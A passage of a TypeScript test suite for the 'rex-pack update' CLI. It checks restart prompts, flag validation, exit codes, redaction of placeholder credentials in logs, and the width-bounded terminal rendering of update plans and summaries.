  assert.equal(byLabel.has("alpha-mini") || byLabel.has("alpha-ssh"), false, "aliases of one host are updated once");
  assert.ok(
    plan.warnings?.some((w) => /alpha-ssh is the same machine as Alpha Studio/.test(w)),
    String(plan.warnings),
  );
  assert.equal(byLabel.get("imposter")!.status, "unreachable");
  assert.match(byLabel.get("imposter")!.error ?? "", /uses this machine's address/);
  assert.equal(byLabel.get("recycled")!.status, "unreachable");
  assert.match(byLabel.get("recycled")!.error ?? "", /mismatch/);
  assert.equal(byLabel.get("ghost")!.status, "unreachable");
  assert.deepEqual(readdirSync(join(sb.root, "sessions")), [], "temporary sessions are killed");
  assert.deepEqual(plan.cleanupWarnings ?? [], []);
  assert.ok(sb.calls().some((c) => c.startsWith("rex -S Alpha Studio new") || c.startsWith("rex -S https://alpha")));
  assert.deepEqual(ranUpdate(sb.calls()), []);
});

const SESSION = [{ session_id: "s-user", label: "work" }];

test("Rex Server with active sessions is skipped under --yes and restarted with --force-rex-restart", {
  timeout: 180_000,
}, async (t) => {
  const sb = sandbox(t);
  installFakes(sb);
  installRexServer(sb, SESSION);
  const plan = targetsOf(parse<PlanJson>(await run(sb, ["--local", "--dry-run", "--json", "--only", "rex"])));
  assert.equal(plan.get("rex-server")!.status, "planned", plan.get("rex-server")!.note ?? "");
  assert.equal(plan.get("rex-server")!.method, "homebrew");

  const skipped = await run(sb, ["--local", "--yes", "--json", "--only", "rex"]);
  assert.equal(skipped.code, 0, skipped.stderr);
  const s = resultsOf(parse<ReportJson>(skipped)).get("rex-server")!;
  assert.deepEqual([s.status, s.reason], ["skipped", "active_sessions"]);
  assert.match(s.note ?? "", /1 active Rex session.*--force-rex-restart/);
  assert.ok(!sb.calls().includes("brew upgrade rex"));

  const forced = await runOrphaned(sb, ["--local", "--yes", "--force-rex-restart", "--json", "--only", "rex"]);
  assert.equal(forced.code, 0, `${forced.stdout}\n${forced.stderr}`);
  const f = resultsOf(parse<ReportJson>(forced)).get("rex-server")!;
  assert.deepEqual([f.status, f.beforeVersion, f.afterVersion], ["updated", "1.0.0", "1.1.0"], f.note ?? "");
  const calls = sb.calls();
  assert.ok(calls.includes("brew upgrade rex"));
  assert.ok(
    calls.some((c) => /^launchctl kickstart|^systemctl --user restart/.test(c)),
    calls.join("\n"),
  );
  assert.ok(!calls.includes("rex server stop --if-idle"), "a forced restart hands off to the supervisor");
});

test("an idle Rex Server is updated and restarted with an atomic stop --if-idle", { timeout: 180_000 }, async (t) => {
  const sb = sandbox(t);
  installFakes(sb);
  installRexServer(sb, []);
  const r = await run(sb, ["--local", "--yes", "--json", "--only", "rex"]);
  assert.equal(r.code, 0, `${r.stdout}\n${r.stderr}`);
  const result = resultsOf(parse<ReportJson>(r)).get("rex-server")!;
  assert.deepEqual([result.status, result.afterVersion], ["updated", "1.1.0"], result.note ?? "");
  const calls = sb.calls();
  assert.ok(calls.includes("rex server stop --if-idle"), calls.join("\n"));
  assert.ok(!calls.some((c) => c.startsWith("launchctl kickstart") || c.includes("--user restart")));
  assert.equal(statSync(result.logPath!).mode & 0o777, 0o600);
});

test("in a real PTY the restart prompt can be declined, and Ctrl-C exits 130 with no escapes", {
  timeout: 180_000,
}, async (t) => {
  if (!HAS_PTY) return t.skip("python3 pty is unavailable");
  const sb = sandbox(t);
  installFakes(sb);
  installRexServer(sb, SESSION);
  const declined = runPty(
    sb,
    ["--local", "--only", "rex", "--no-color"],
    [
      ["Proceed with updates?", "y\n"],
      ["Restart Rex Server anyway?", "n\n"],
    ],
  );
  assert.equal(declined.code, 0, declined.stdout);
  assert.match(declined.stdout, /has 1 active session\(s\)/);
  assert.match(declined.stdout, /restart not confirmed/);
  assert.ok(!sb.calls().includes("brew upgrade rex"));
  assert.ok(!declined.stdout.includes("\x1b"), "--no-color writes no escape sequences");

  const interrupted = runPty(sb, ["--local", "--only", "claude", "--no-color"], [["Proceed with updates?", "\x03"]]);
  assert.equal(interrupted.code, 130, interrupted.stdout);
  assert.ok(!interrupted.stdout.includes("No changes made"));
  assert.ok(!interrupted.stdout.includes("\x1b"));
  assert.equal(sb.version("claude"), "2.1.0");
  assert.ok(!sb.calls().includes("claude update"));
});

test("a failed update writes a redacted failure log and exits 1; missing CLIs are never installed", {
  timeout: 120_000,
}, async (t) => {
  const sb = sandbox(t);
  installFakes(sb);
  script(
    join(sb.bin, "claude"),
    `echo "claude $*" >>"$FAKE_ROOT/calls.log"
case "$1" in --version) echo "2.1.0 (Claude Code)" ;; update) echo "fetch https://bob:hunter2@dl.example/x?sig=abc123 failed, key=$LEAK_TOKEN" >&2; exit 7 ;; esac`,
  );
  const r = await run(sb, ["--local", "--yes", "--json", "--only", "claude,pi,muse"]);
  assert.equal(r.code, 1);
  const results = resultsOf(parse<ReportJson>(r));
  const claude = results.get("claude")!;
  assert.equal(claude.status, "failed");
  assert.match(claude.note ?? "", /^exit 7/);
  assertNoLeaks(r.stdout, "report");
  const log = readFileSync(claude.logPath!, "utf8");
  assertNoLeaks(log, "failure log");
  assert.match(log, /exit code: 7/);
  assert.equal(results.get("pi")!.reason, "not_installed");
  assert.equal(results.get("muse")!.reason, "not_installed");
  assert.ok(!sb.calls().some((c) => /^(npm|brew|mise|sudo) /.test(c) && /install|upgrade/.test(c)));
});

// CLI validation and exit codes.

/** A fake `rex` on PATH that lists two SSH accounts on one unverified machine. */
function a5FleetRex(sb: Sandbox): void {
  script(join(sb.bin, "rex"), `exec ${quote(process.execPath)} "$FAKE_ROOT/fake-rex.mjs" "$@"`);
  fakeRex(
    sb,
    rexState(sb, {
      hosts: [
        { label: "alice-box", endpoints: ["ssh://alice@shared.example"] },
        { label: "bob-box", endpoints: ["ssh://bob@shared.example"] },
      ],
    }),
  );
}

const A5_REFUSALS: Array<[string, string[], RegExp]> = [
  ["--local with --hosts", ["--local", "--hosts", "x", "--yes"], /--local and --hosts can't be used together/],
  ["--force-rex-restart without --yes", ["--local", "--force-rex-restart", "--dry-run"], /requires --yes/],
  ["--json without --yes or --dry-run", ["--local", "--json"], /--json requires --yes or --dry-run/],
  ["non-TTY stdin without --yes or --dry-run", ["--local"], /non-interactive mode requires --yes or --dry-run/],
  ["unparseable --timeout", ["--local", "--yes", "--timeout", "soon"], /--timeout must be between 5s and 30m/],
  ["too-short --timeout", ["--local", "--yes", "--timeout", "1s"], /--timeout must be between 5s and 30m/],
  ["too-long --timeout", ["--local", "--yes", "--timeout", "31m"], /--timeout must be between 5s and 30m/],
  ["empty --only", ["--local", "--yes", "--only", ""], /--only needs at least one target name/],
  ["--only with an empty entry", ["--local", "--yes", "--only", "claude,"], /no empty entries/],
  ["unknown --only", ["--local", "--yes", "--only", "nope"], /unknown update target "nope" \(known: .*claude/],
  ["empty --hosts", ["--yes", "--json", "--hosts", ""], /--hosts needs a comma-separated list/],
  [
    "unknown --hosts",
    ["--yes", "--json", "--hosts", "nowhere"],
    /Unknown host: nowhere\. Available: .*alice-box, bob-box/,
  ],
  [
    "ambiguous --hosts",
    ["--yes", "--json", "--hosts", "shared.example"],
    /"shared\.example" is ambiguous: it matches alice-box, bob-box/,
  ],
  ["unknown flag", ["--local", "--yes", "--bogus"], /Unknown option '--bogus'/],
  ["positional argument", ["--local", "--yes", "extra"], /Unexpected argument 'extra'/],
];

test("invalid flag combinations and values exit 2 with a clear message and change nothing", {
  timeout: 120_000,
}, async (t) => {
  const sb = sandbox(t);
  installFakes(sb);
  a5FleetRex(sb);
  for (const [name, args, message] of A5_REFUSALS) {
    const r = await run(sb, args);
    assert.equal(r.code, 2, `${name}: ${r.stdout}\n${r.stderr}`);
    assert.match(r.stderr, /^rex-pack: update: /, name);
    assert.match(r.stderr, message, name);
    assert.equal(r.stdout, "", name);
  }
  assert.deepEqual(ranUpdate(sb.calls()), []);
  assert.ok(!sb.calls().some((c) => c.startsWith("rex -S ")), "an ambiguous or unknown host is never probed");
  assert.deepEqual(readdirSync(join(sb.root, "sessions")), []);
  assert.deepEqual(logFiles(sb), []);
  assert.equal(sb.version("claude"), "2.1.0");
});

test("SIGTERM mid-run exits 143 and stops before later targets", { timeout: 120_000 }, async (t) => {
  const sb = sandbox(t);
  installFakes(sb);
  const started = join(sb.root, "claude-started");
  script(
    join(sb.bin, "claude"),
    `echo "claude $*" >>"$FAKE_ROOT/calls.log"
case "$1" in --version) echo "2.1.0 (Claude Code)" ;; update) touch ${quote(started)}; sleep 30 ;; esac`,
  );
  const child = spawn(process.execPath, [DIST_CLI, "update", "--local", "--yes", "--json", "--only", "claude,codex"], {
    cwd: sb.root,
    env: sb.env,
  });
  t.after(() => child.kill("SIGKILL"));
  let stdout = "";
  child.stdout.on("data", (c) => {
    stdout += c;
  });
  const exited = new Promise<number | null>((resolve) => child.on("close", (code) => resolve(code)));
  for (let i = 0; i < 300 && !existsSync(started); i++) await sleep(100);
  assert.ok(existsSync(started), "claude update never started");
  const sentAt = Date.now();
  child.kill("SIGTERM");
  assert.equal(await exited, 143, stdout);
  assert.ok(Date.now() - sentAt < 20_000, "SIGTERM must not wait for the update to finish");
  const calls = sb.calls();
  assert.ok(calls.includes("claude update"));
  assert.ok(!calls.some((c) => c.includes("install -g @openai/codex")), calls.join("\n"));
  assert.equal(sb.version("codex"), "0.40.0");
});

test("declining 'Proceed with updates?' in a PTY prints 'No changes made.' and runs nothing", {
  timeout: 120_000,
}, async (t) => {
  if (!HAS_PTY) return t.skip("python3 pty is unavailable");
  const sb = sandbox(t);
  installFakes(sb);
  const r = runPty(sb, ["--local", "--only", "claude,codex", "--no-color"], [["Proceed with updates? [y/N]", "n\n"]]);
  assert.equal(r.code, 0, r.stdout);
  assert.match(r.stdout, /No changes made\./);
  assert.deepEqual(ranUpdate(sb.calls()), []);
  assert.deepEqual(logFiles(sb), []);
  assert.equal(sb.version("claude"), "2.1.0");
});

test("an update that leaves the version unchanged reports already_latest and exits 0", {
  timeout: 120_000,
}, async (t) => {
  const sb = sandbox(t);
  installFakes(sb);
  fakeCli(sb, join(sb.bin, "claude"), "claude", "$v (Claude Code)", "2.1.0", "2.1.0");
  const r = await run(sb, ["--local", "--yes", "--json", "--only", "claude"]);
  assert.equal(r.code, 0, `${r.stdout}\n${r.stderr}`);
  const report = parse<ReportJson>(r);
  assert.equal(report.exitCode, 0);
  const claude = resultsOf(report).get("claude")!;
  assert.deepEqual([claude.status, claude.beforeVersion, claude.afterVersion], ["already_latest", "2.1.0", "2.1.0"]);
  assert.ok(sb.calls().includes("claude update"));
});

// Terminal rendering and the live display: the built CLI through a pipe and a sized PTY, then the pure
// renderers and createLiveDisplay against a fixed fleet at every width from 40 to 120 columns.
const D5_WIDTHS = [40, 50, 60, 72, 80, 100, 120] as const;
const D5_ESC = new RegExp(`${String.fromCharCode(27)}\\[[0-9;?]*[A-Za-z]`, "g");
const D5_LONG_COMMAND =
  "env NPM_CONFIG_PREFIX=/opt/homebrew npm --prefix " +
  "'/Users/jesse/Library/Application Support/some very long folder name/that keeps going and going' " +
  "install -g @openai/codex@latest";
const D5_LONG_LOG =
  "/Users/jesse/.local/state/rex-pack/updates/20261201T000000Z-abcdef/" +
  "0123456789abcdef-codex-with-a-really-long-name-that-must-wrap.log";
const D5_UTF8 = (width: number): RenderOptions => ({ width, color: true, utf8: true, tty: true });
const D5_PLAIN = (width: number): RenderOptions => ({ width, color: false, utf8: false, tty: false });

/** Every visible row (cursor movement and colors removed, split at CR and LF) fits in `width` columns. */
function d5AssertFits(text: string, width: number, what: string): void {
  for (const line of text.replace(D5_ESC, "").split(/[\r\n]/)) {
    assert.ok(displayWidth(line) <= width, `${what}: row is ${displayWidth(line)} > ${width}: ${JSON.stringify(line)}`);
  }
}

function d5AssertPlain(text: string, what: string): void {
  assert.ok(!text.includes("\x1b"), `${what} has an escape sequence`);
  assert.match(text, /^[\n -~]*$/, `${what} has non-ASCII output`);
}

/** Text with colors removed and wrapped lines joined back together. */
const d5Flat = (text: string): string => text.replace(D5_ESC, "").replace(/\s+/g, " ");

/** Each `[ok]`/`[--]`/`[!!]` record before the summary, joined with its indented continuation lines. */
function d5SettledRecords(text: string): string[] {
  const end = text.search(/^rex-pack update \| finished/m);
  const records: string[] = [];
  let open = false;
  for (const line of (end >= 0 ? text.slice(0, end) : text).split("\n")) {
    if (/^\[(ok|--|!!)\] /.test(line)) records.push(line);
    else if (open && /^ +\S/.test(line)) records[records.length - 1] += `\n${line}`;
    else open = false;
    open ||= /^\[(ok|--|!!)\] /.test(line);
  }
  return records.map((r) => d5Flat(r).trim());
}

/** Text after `prefix` on the line that holds `anchor` plus every continuation line indented to match. */
function d5Unwrap(text: string, prefix: string, anchor = prefix): string {
  const lines = text.split("\n");
  const start = lines.findIndex((l) => l.includes(anchor));
  assert.ok(start >= 0, `no line contains ${anchor}`);
  const col = lines[start]!.indexOf(prefix) + prefix.length;
  let out = lines[start]!.slice(col);
  for (const line of lines.slice(start + 1)) {
    if (line.length <= col || line.slice(0, col).trim() !== "") break;
    out += line.slice(col);
  }
  return out;
}

function d5Target(id: string, extra: Partial<TargetPlan> = {}): TargetPlan {
  return {
    ...{ targetId: id, kind: id === "rex-server" ? "rex-server" : "cli", label: id, aliases: [] },
    ...{ customWrapper: false, status: "planned", method: "native", reason: null, note: null, action: null },
    ...{ displayCommand: `${id} update`, currentVersion: "2.1.330", diskVersion: null, needsRestartConfirm: false },
    ...extra,
  };
}

function d5Plan(dryRun = true): UpdatePlan {
  const host = { selector: null, endpoint: null, status: "ok" as const, error: null };
  return {
    ...{ runId: "run", createdAt: "2026-12-01T00:00:00.000Z", dryRun },
    hosts: [
      {
        ...host,
        ...{ hostLabel: "Mercury.local", hostId: "host-local", isLocal: true },
        targets: [
          d5Target("claude"),
          d5Target("codex", { method: "npm", displayCommand: D5_LONG_COMMAND }),
          d5Target("muse", { status: "skipped", reason: "not_installed", currentVersion: null, displayCommand: null }),
          d5Target("rex-server", {
            ...{ status: "skipped", reason: "managed_by_rex_app", note: "managed by Rex.app" },
            ...{ currentVersion: "0.1.0-preview.25", displayCommand: null },
          }),
        ],
      },
      {
        ...host,
        ...{ hostLabel: "afk", selector: "afk", hostId: "host-afk", endpoint: "https://rex-afk.example.ts.net" },
        isLocal: false,
        targets: [
          d5Target("claude", { method: "mise", displayCommand: "mise upgrade claude" }),
          d5Target("rex-server", {
            ...{ method: "release_archive", needsRestartConfirm: true, currentVersion: "0.1.0-preview.24" },
            action: {
              ...{ kind: "rex-archive", channel: "preview", os: "linux", arch: "amd64" },
              ...{ destPath: "/home/jesse/.local/bin/rex", serviceManager: "systemd-user" },
            },
            displayCommand: "install rex preview release (linux-amd64)",
          }),
        ],
      },
      {
        ...host,
        ...{ hostLabel: "old-box", selector: "old-box", hostId: null, isLocal: false, status: "unreachable" },
        error: "connection refused after 30s while dialing the configured endpoint",
        targets: [],
      },
    ],
  };
}

function d5Result(id: string, extra: Partial<TargetResult> = {}): TargetResult {
  return {
    ...{ targetId: id, label: id, status: "updated", reason: null, method: "native", note: null },
    ...{ beforeVersion: "2.1.330", afterVersion: "2.1.332", diskVersion: null, displayCommand: null },
    ...{ exitCode: 0, durationMs: 12_100, logPath: null },
    ...extra,
  };
}

function d5Report(): ExecutedUpdateReport {
  const ok = { endpoint: null, status: "ok" as const, error: null };
  const hosts: HostReport[] = [
    {
      ...{ ...ok, hostLabel: "Mercury.local", hostId: "host-local", isLocal: true },
      results: [
        d5Result("claude"),
        d5Result("codex", {
          ...{ status: "failed", note: "exit 1: npm ERR! code EACCES permission denied" },
          ...{ logPath: D5_LONG_LOG, afterVersion: null },
        }),
        d5Result("muse", { status: "skipped", reason: "not_installed", durationMs: null }),
        d5Result("agy", { status: "already_latest", beforeVersion: "1.5.21", afterVersion: "1.5.21" }),
      ],
    },
    {
      ...{ ...ok, hostLabel: "afk", hostId: "host-afk", isLocal: false },
      results: [
        d5Result("rex-server", {
          ...{ status: "restart_pending", reason: "active_sessions" },
          ...{ beforeVersion: "0.1.0", afterVersion: "0.1.0", diskVersion: "0.1.1" },
        }),
      ],
    },
    {
      ...{ ...ok, hostLabel: "old-box", hostId: null, isLocal: false, status: "unreachable" },
      error: "connection refused",
      results: [d5Result("claude", { status: "skipped", reason: "host_unreachable", logPath: D5_LONG_LOG })],
    },
  ];
  return {
    ...{ runId: "run", startedAt: "2026-12-01T00:00:00.000Z", finishedAt: "2026-12-01T00:01:03.000Z" },
    ...{ dryRun: false, exitCode: 1, hosts, logDir: "/Users/jesse/.local/state/rex-pack/updates/run" },
    summary: summarizeReport({ hosts }),
  };
}

function d5RunningState() {
  const state = liveStateFromPlan(d5Plan(false), 0);
  const start = { hostId: "local", hostLabel: "Mercury.local", targetId: "claude", label: "claude" };
  applyUpdateEvent(state, { type: "target_start", ...start, method: "native" }, 1_000);
  applyUpdateEvent(
    state,
    { type: "target_done", hostId: "host-afk", hostLabel: "afk", result: d5Result("claude") },
    2_000,
  );
  state.now = 5_000;
  return state;
}

function d5Events(): UpdateEvent[] {
  const r = d5Report();
  const local = { hostId: "local", hostLabel: "Mercury.local" };
  return [
    { type: "discovery_start" },
    { type: "plan_ready", plan: d5Plan(false) },
    { type: "target_start", ...local, targetId: "claude", label: "claude", method: "native" },
    { type: "target_done", ...local, result: r.hosts[0]!.results[0]! },
    { type: "target_start", ...local, targetId: "codex", label: "codex", method: "npm" },
    { type: "target_done", ...local, result: r.hosts[0]!.results[1]! },
    { type: "target_done", hostId: "host-afk", hostLabel: "afk", result: d5Result("claude", { method: "mise" }) },
    { type: "host_done", host: r.hosts[0]! },
    { type: "host_done", host: r.hosts[1]! },
  ];
}

class D5Stream implements LiveDisplayStream {
  chunks: string[] = [];
  listeners: Array<() => void> = [];
  isTTY: boolean;
  columns: number;
  rows: number;
  constructor(isTTY: boolean, columns: number, rows: number) {
    [this.isTTY, this.columns, this.rows] = [isTTY, columns, rows];
  }
  write(chunk: string): boolean {
    this.chunks.push(chunk);
    return true;
  }
  on(_event: "resize", fn: () => void): void {
    this.listeners.push(fn);
  }
  off(_event: "resize", fn: () => void): void {
    this.listeners = this.listeners.filter((l) => l !== fn);
  }
  get text(): string {
    return this.chunks.join("");
  }
}

function d5Timers() {
  let fn: (() => void) | null = null;
  return {
    hooks: {
      setInterval: (f: () => void) => {
        fn = f;
        return 1;
      },
      clearInterval: () => {
        fn = null;
      },
    },
    tick: () => fn?.(),
    get active() {
      return fn !== null;
    },
  };
}

test("the built CLI fits 40..120 columns and writes zero escapes through a pipe in every plain mode", {
  timeout: 240_000,
}, async (t) => {
  const sb = sandbox(t, WRAPPER);
  installFakes(sb);
  const modes: Array<[string, NodeJS.ProcessEnv, string[]]> = [
    ["TERM=dumb", { TERM: "dumb" }, []],
    ["NO_COLOR=1", { TERM: "xterm-256color", NO_COLOR: "1" }, []],
    ["FORCE_COLOR=1 into a pipe", { TERM: "xterm-256color", FORCE_COLOR: "1" }, []],
    ["--no-color", { TERM: "xterm-256color" }, ["--no-color"]],
    ["--ascii", { TERM: "xterm-256color" }, ["--ascii"]],
  ];
  for (const width of D5_WIDTHS) {
    for (const [name, env, flags] of width === 40 ? modes : modes.slice(0, 1)) {
      const r = await run({ ...sb, env: { ...sb.env, ...env, COLUMNS: String(width) } }, [
        "--local",
        "--dry-run",
        ...flags,
      ]);
      const what = `${name} dry run @${width}`;
      assert.equal(r.code, 0, `${what}: ${r.stderr}`);
      d5AssertPlain(r.stdout, what);
      d5AssertFits(r.stdout, width, what);
      assert.match(r.stdout, /^rex-pack update \| checking hosts\.\.\.\n/, what);
      assert.match(r.stdout, /\[local\] /, what);
      assert.match(d5Flat(r.stdout), /Dry run: nothing was changed\./, what);
      assert.match(r.stdout, /^ {4}\$ /m, `${what} shows the commands it would run`);
    }
  }
  const r = await run({ ...sb, env: { ...sb.env, COLUMNS: "40" } }, ["--local", "--yes", "--only", "claude,codex,pi"]);
  assert.equal(r.code, 0, r.stderr);
  d5AssertPlain(r.stdout, "--yes into a pipe");
  d5AssertFits(r.stdout, 40, "--yes into a pipe");
  const settled = d5SettledRecords(r.stdout);
  for (const id of ["claude", "codex", "pi"]) {
    assert.equal(settled.filter((e) => e.includes(` / ${id}:`)).length, 1, `the ${id} record is written once`);
  }
  assert.match(settled.find((e) => e.includes(" / claude:")) ?? "", /^\[ok\] [^/]+ \/ claude: 2\.1\.0 -> 2\.1\.5/);
  assert.match(settled.find((e) => e.includes(" / pi:")) ?? "", /^\[--\] [^/]+ \/ pi: skipped: not installed/);
  assertNoLeaks(r.stdout, "pipe output");
});

test("in a sized PTY the live frame redraws within the width, and a short terminal falls back to appending", {
  timeout: 120_000,
}, async (t) => {
  if (!HAS_PTY) return t.skip("python3 pty is unavailable");
  const sb = sandbox(t);
  installFakes(sb);
  const pty = (size: string) =>
    runPty({ ...sb, env: { ...sb.env, TERM: "xterm-256color", PTY_SIZE: size } }, ["--local", "--yes"], []);
  const live = pty("40x60");
  assert.equal(live.code, 0, live.stdout);
  assert.ok(live.stdout.includes("\x1b[1A"), "the live frame is redrawn in place");
  assert.match(live.stdout, /🦖 rex-pack update/);
  d5AssertFits(live.stdout, 60, "live PTY");
  assert.match(d5Flat(live.stdout), /✅ claude +2\.1\.0 → 2\.1\.5/);
  assertNoLeaks(live.stdout, "live PTY");

  const short = pty("5x80");
  assert.equal(short.code, 0, short.stdout);
  const plan = short.stdout.indexOf("updates planned");
  assert.ok(plan > 0, short.stdout);
  const after = short.stdout.slice(plan);
  assert.ok(!after.includes("\x1b[1A"), "no cursor-up once the frame is taller than the terminal");
  assert.match(d5Flat(after), /✅ [^/]+? \/ claude: already latest \(2\.1\.5\)/);
  d5AssertFits(short.stdout, 80, "short PTY");
});

test("renderPlan, renderLiveFrame, renderSummary, and renderSettledLine fit every width from 40 to 120", () => {
  for (const width of D5_WIDTHS) {
    for (const opts of [D5_UTF8(width), D5_PLAIN(width)]) {
      const mode = `${opts.utf8 ? "utf8" : "plain"}@${width}`;
      const outputs = {
        plan: renderPlan(d5Plan(), { ...opts, showCommands: true }),
        frame: renderLiveFrame(d5RunningState(), opts),
        summary: renderSummary(d5Report(), opts),
        settled: renderSettledLine("afk", d5Result("codex", { status: "failed", note: "x".repeat(90) }), opts),
      };
      for (const [name, text] of Object.entries(outputs)) {
        d5AssertFits(text, width, `${name} ${mode}`);
        if (!opts.utf8) d5AssertPlain(text, `${name} ${mode}`);
      }
      const plan = d5Flat(outputs.plan);
      assert.match(plan, /Mercury\.local/);
      assert.match(plan, /not reachable: connection refused after 30s while dialing the configured endpoint/);
      assert.match(plan, /skipped: not installed/);
      assert.match(plan, /asks before restarting/);
      assert.match(plan, /Dry run: nothing was changed\./);
      const bare = outputs.plan.replace(D5_ESC, "");
      assert.equal(d5Unwrap(bare, "$ "), "claude update");
      assert.equal(d5Unwrap(bare, "$ ", "$ env"), D5_LONG_COMMAND, `a long command wraps losslessly ${mode}`);
      const summary = d5Flat(outputs.summary);
      assert.equal(d5Unwrap(outputs.summary.replace(D5_ESC, ""), "log: "), D5_LONG_LOG, `full log path ${mode}`);
      assert.match(summary, /Mercury\.local \/ codex: exit 1: npm ERR! code EACCES permission denied/);
      assert.equal(summary.split("connection refused").length, 2);
      assert.match(summary, /0\.1\.0 running, 0\.1\.1 on disk\. Restart pending/);
      assert.match(d5Flat(outputs.settled), /afk \/ codex: failed:/);
    }
  }
  assert.ok(!renderPlan(d5Plan(), D5_PLAIN(80)).includes("$ "), "commands only with showCommands");
  const utf8 = renderLiveFrame(d5RunningState(), D5_UTF8(100));
  for (const want of [/⠋/, /✅/, /2\.1\.330 → 2\.1\.332/, /12\.1s/, /▰/, /3\/6/]) assert.match(utf8, want);
  const ascii = renderLiveFrame(d5RunningState(), D5_PLAIN(100));
  for (const want of [/\[\|\]/, /\[ok\]/, /\[--\]/, /2\.1\.330 -> 2\.1\.332/, /#+-+ 3\/6/]) assert.match(ascii, want);
  const summary = renderSummary(d5Report(), D5_PLAIN(100));
  assert.match(d5Flat(summary), /1 updated \| 1 already latest \| 2 skipped \| 1 restart pending \| 1 failed/);
  assert.match(summary, /\[!!\] codex/);
  assert.match(renderPlan(d5Plan(), D5_PLAIN(100)), /^rex-pack update \| 3 hosts/);
  assert.match(renderPlan(d5Plan(), D5_UTF8(100)), /🦖 rex-pack update/);
  assert.match(renderSettledLine("afk", d5Result("codex", { status: "failed" }), D5_PLAIN(40)), /^\[!!\] afk \/ codex/);
});

test("resolveRenderOptions is plain for NO_COLOR, --no-color, --ascii, TERM=dumb, and pipes", () => {
  const tty = { isTTY: true, columns: 160, rows: 50 };
  const live = resolveRenderOptions({ stdout: tty, env: { TERM: "xterm-256color" } });
  assert.deepEqual(live, { width: 100, height: 50, color: true, utf8: true, tty: true });
  const plain = [
    resolveRenderOptions({ stdout: tty, env: { NO_COLOR: "1" } }),
    resolveRenderOptions({ stdout: tty, env: {}, noColor: true }),
    resolveRenderOptions({ stdout: tty, env: {}, ascii: true }),
    resolveRenderOptions({ stdout: tty, env: { TERM: "dumb" } }),
    resolveRenderOptions({ stdout: { isTTY: false, columns: 200 }, env: { FORCE_COLOR: "1" } }),
  ];
  for (const opts of plain) assert.deepEqual([opts.color, opts.utf8], [false, false]);
  assert.deepEqual([plain[4]!.tty, plain[4]!.width], [false, 80], "a pipe ignores its columns");
  assert.equal(resolveRenderOptions({ stdout: { isTTY: true, columns: 20 }, env: {} }).width, 40);
});

test("createLiveDisplay redraws a live TTY frame, follows a resize, and stops cleanly", () => {
  const stream = new D5Stream(true, 100, 40);
  const timers = d5Timers();
  let clock = 0;
  const display = createLiveDisplay(stream, resolveRenderOptions({ stdout: stream, env: {} }), {
    ...timers.hooks,
    now: () => clock,
  });
  assert.equal(display.mode, "live");
  const all = d5Events();
  for (const event of all.slice(0, 4)) {
    clock += 500;
    display.onEvent(event);
    timers.tick();
  }
  assert.ok(stream.text.includes("\x1b[1A"), "live mode redraws in place");
  assert.equal(stream.listeners.length, 1, "listens for resize");
  stream.chunks = [];
  stream.columns = 40;
  for (const listener of stream.listeners) listener();
  for (const event of all.slice(4)) {
    clock += 500;
    display.onEvent(event);
    timers.tick();
  }
  d5AssertFits(stream.text, 40, "after resize");
  display.finish(d5Report());
  assert.equal(timers.active, false, "finish stops the spinner");
  assert.equal(stream.listeners.length, 0, "finish removes the resize listener");
  const tail = stream.chunks.at(-1)!;
  assert.match(tail, /Failures:/);
  assert.ok(!tail.includes("\x1b[1A"), "the summary is written plainly after the live region is cleared");
});

test("createLiveDisplay falls back to append-only lines when the frame is taller than the terminal", () => {
  const stream = new D5Stream(true, 80, 6);
  const timers = d5Timers();
  const display = createLiveDisplay(stream, resolveRenderOptions({ stdout: stream, env: {} }), timers.hooks);
  const all = d5Events();
  display.onEvent(all[0]!);
  display.onEvent(all[1]!);
  assert.equal(display.mode, "append");
  assert.equal(timers.active, false);
  const before = stream.text.length;
  for (const event of all.slice(2)) display.onEvent(event);
  const appended = stream.text.slice(before);
  assert.ok(!appended.includes("\x1b[1A"), "no cursor-up after the fallback");
  assert.match(d5Flat(appended), /✅ Mercury\.local \/ claude: 2\.1\.330 → 2\.1\.332/);
  assert.match(d5Flat(appended), /❌ Mercury\.local \/ codex: failed:/);
  display.finish(d5Report());
});

test("createLiveDisplay is append-only ASCII with zero escapes for every plain mode", () => {
  const tty = { isTTY: true, columns: 80, rows: 40 };
  const cases: Array<[string, Parameters<typeof resolveRenderOptions>[0] & { stdout: typeof tty }]> = [
    ["NO_COLOR=1", { env: { NO_COLOR: "1" }, stdout: tty }],
    ["--no-color", { env: {}, noColor: true, stdout: tty }],
    ["--ascii", { env: {}, ascii: true, stdout: tty }],
    ["TERM=dumb", { env: { TERM: "dumb" }, stdout: tty }],
    ["a pipe with FORCE_COLOR=1", { env: { FORCE_COLOR: "1" }, stdout: { ...tty, isTTY: false } }],
  ];
  for (const [name, input] of cases) {
    const stream = new D5Stream(input.stdout.isTTY, 40, 40);
    const timers = d5Timers();
    const display = createLiveDisplay(stream, { ...resolveRenderOptions(input), width: 40 }, timers.hooks);
    assert.equal(display.mode, "append", name);
    for (const event of d5Events()) {
      display.onEvent(event);
      timers.tick();
    }
    display.pause();
    display.print("plan text\n");
    display.resume();
    display.finish(d5Report());
    assert.equal(timers.active, false, `${name}: no spinner timer in plain mode`);
    d5AssertPlain(stream.text, name);
    d5AssertFits(stream.text, 40, name);
    assert.match(stream.text, /^rex-pack update \| checking hosts\.\.\.\n/, name);
    const text = d5Flat(stream.text);
    assert.match(text, /\[ok\] Mercury\.local \/ claude: 2\.1\.330 -> 2\.1\.332 \(12\.1s\)/, name);
    assert.match(text, /\[!!\] Mercury\.local \/ codex: failed:/, name);
    assert.match(text, /\[--\] Mercury\.local \/ muse: skipped: not installed/, name);
    assert.match(stream.text, /Failures:/, name);
    const claude = stream.text.split("\n").filter((l) => l.startsWith("[ok] Mercury.local / claude"));
    assert.equal(claude.length, 1, `${name}: each settled line is written once`);
  }
});

test("an unreachable host gets one warning and a shared log directory", () => {
  const report = d5Report();
  const host = report.hosts[2]!;
  host.error =
    "server status request timed out after 10s; increase --timeout: context deadline exceeded (log: /tmp/probe.log)";
  report.hosts = [host];
  report.summary = summarizeReport(report);
  const summary = d5Flat(renderSummary(report, D5_PLAIN(80)));
  assert.match(summary, /old-box .*not reachable: server status request timed out after 10s/);
  assert.equal(summary.split("old-box").length, 2);
  assert.doesNotMatch(summary, /Failures:|deadline exceeded|probe.log/);
  assert.match(summary, /Logs: /);
});

test("host labels and errors never show credentials, and long labels stay ASCII at 40 columns", () => {
  const label = "https://jesse:hunter2@rex-afk.example.ts.net/?token=qwerty123456&sig=abcdef";
  const p = d5Plan(false);
  p.hosts[1]!.hostLabel = label;
  p.hosts[2]!.error = `dial https://jesse:hunter2@old-box.example.ts.net failed with api_key=${"z".repeat(20)}`;
